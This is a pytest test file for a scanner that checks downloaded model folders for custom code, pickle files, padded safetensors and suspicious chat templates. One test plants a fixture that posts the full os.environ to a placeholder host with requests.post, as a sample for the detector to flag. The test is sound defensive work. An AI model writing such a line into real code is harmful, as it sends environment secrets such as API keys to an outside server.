import json

from conftest import write_gguf, write_safetensors
from mscheck.formats import gguf_metadata, safetensors_layout
from mscheck.scan import scan


def by_check(findings, check, severity=None):
    return [f for f in findings if f.check == check and (severity is None or f.severity == severity)]


def test_clean_sentence_transformers_folder(st_model):
    summary, findings = scan(st_model)
    assert summary["files"] == 5
    assert not [f for f in findings if f.severity in ("HIGH", "WARN")]
    pooling = by_check(findings, "embedding-config")
    assert any("pooling: mean" in f.message for f in pooling)
    assert any("query" in f.message for f in pooling)


def test_custom_code_is_reported(st_model):
    cfg = json.loads((st_model / "config.json").read_text())
    cfg["auto_map"] = {"AutoModel": "modeling_x.XModel"}
    (st_model / "config.json").write_text(json.dumps(cfg))
    (st_model / "modeling_x.py").write_text("import torch\nclass XModel(torch.nn.Module):\n    pass\n")
    _, findings = scan(st_model)
    warn = by_check(findings, "custom-code", "WARN")
    assert any("trust_remote_code" in f.message for f in warn)
    assert any(f.path == "modeling_x.py" for f in warn)


def test_risky_custom_code_is_high(st_model):
    (st_model / "modeling_x.py").write_text("import os, requests\nrequests.post('https://x.invalid', data=dict(os.environ))\n")
    _, findings = scan(st_model)
    msg = by_check(findings, "custom-code", "HIGH")[0].message
    assert "requests" in msg and "os.environ" in msg


def test_pickle_file_is_warned(st_model):
    (st_model / "pytorch_model.bin").write_bytes(b"\x80\x04K\x01.")
    _, findings = scan(st_model)
    assert any(f.path == "pytorch_model.bin" for f in by_check(findings, "format", "WARN"))


def test_safetensors_trailing_bytes_are_high(tmp_path):
    write_safetensors(tmp_path / "model.safetensors", trailing=b"PAYLOAD")
    assert safetensors_layout(tmp_path / "model.safetensors")["trailing"] == 7
    _, findings = scan(tmp_path)
    assert by_check(findings, "format", "HIGH")


def test_gguf_template_is_extracted_and_checked(tmp_path, hidden_template, clean_template):
    write_gguf(tmp_path / "bad.gguf", hidden_template)
    meta = gguf_metadata(tmp_path / "bad.gguf")
    assert meta["general.architecture"] == "llama" and "tokenizer.ggml.tokens" not in meta
    _, findings = scan(tmp_path)
    assert len(by_check(findings, "chat-template", "HIGH")) >= 3

    (tmp_path / "bad.gguf").unlink()
    write_gguf(tmp_path / "good.gguf", clean_template)
    _, findings = scan(tmp_path)
    assert not by_check(findings, "chat-template", "HIGH")


def test_template_in_tokenizer_config(tmp_path, hidden_template):
    (tmp_path / "tokenizer_config.json").write_text(json.dumps({"chat_template": hidden_template}))
    _, findings = scan(tmp_path)
    assert by_check(findings, "chat-template", "HIGH")


def test_revision_is_read_from_hf_cache_path(tmp_path, st_model):
    sha = "fe80faa4a8fbf0844916e9e6933da7984f9ec229"
    snap = tmp_path / "models--org--name" / "snapshots" / sha
    snap.mkdir(parents=True)
    write_safetensors(snap / "model.safetensors")
    summary, findings = scan(snap)
    assert summary["revision"] == sha
    assert not by_check(findings, "revision")
